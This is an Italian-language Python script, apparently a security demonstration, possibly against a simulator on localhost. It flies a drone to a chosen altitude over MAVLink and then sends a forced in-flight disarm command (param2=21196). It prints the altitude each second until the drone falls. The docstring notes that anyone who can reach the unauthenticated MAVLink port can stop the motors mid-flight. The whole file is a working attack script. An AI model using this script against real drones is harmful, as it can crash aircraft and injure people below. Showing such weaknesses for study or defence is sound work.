#!/usr/bin/env python3
"""Fa cadere il drone: in volo, disarmo forzato (param2=21196).

    python3 scripts/demo_crash.py

È l'attacco che rende l'idea: chi raggiunge la porta MAVLink può togliere
l'alimentazione ai motori in volo. Nessuna credenziale, nessun consenso.
"""
import argparse
import time

from mav_common import altitude, connect, disarm_in_flight, ensure_flying

RESULTS = {0: "accettato", 1: "rifiutato", 4: "fallito"}


def main():
    ap = argparse.ArgumentParser(description="Caduta del drone")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=5761)
    ap.add_argument("--altitude", type=float, default=8)
    args = ap.parse_args()

    conn, _ = connect(args.host, args.port)
    print(f"porto il drone a {args.altitude:.0f} m...")
    ensure_flying(conn, args.altitude)

    print("disarmo forzato in volo (param2=21196)")
    result = disarm_in_flight(conn)
    print(f"risposta al disarmo: {RESULTS.get(result, result)}")

    print("quota, secondo per secondo:")
    for i in range(1, 16):
        time.sleep(1)
        alt = altitude(conn, timeout=2)
        if alt is None:
            continue
        print(f"  {i:2d}s  {alt:5.1f} m")
        if alt < 0.5:
            print("il drone è caduto: i motori si sono fermati in volo")
            return
    print("il drone non è ancora a terra: guarda il portale o ripeti la demo")


if __name__ == "__main__":
    main()
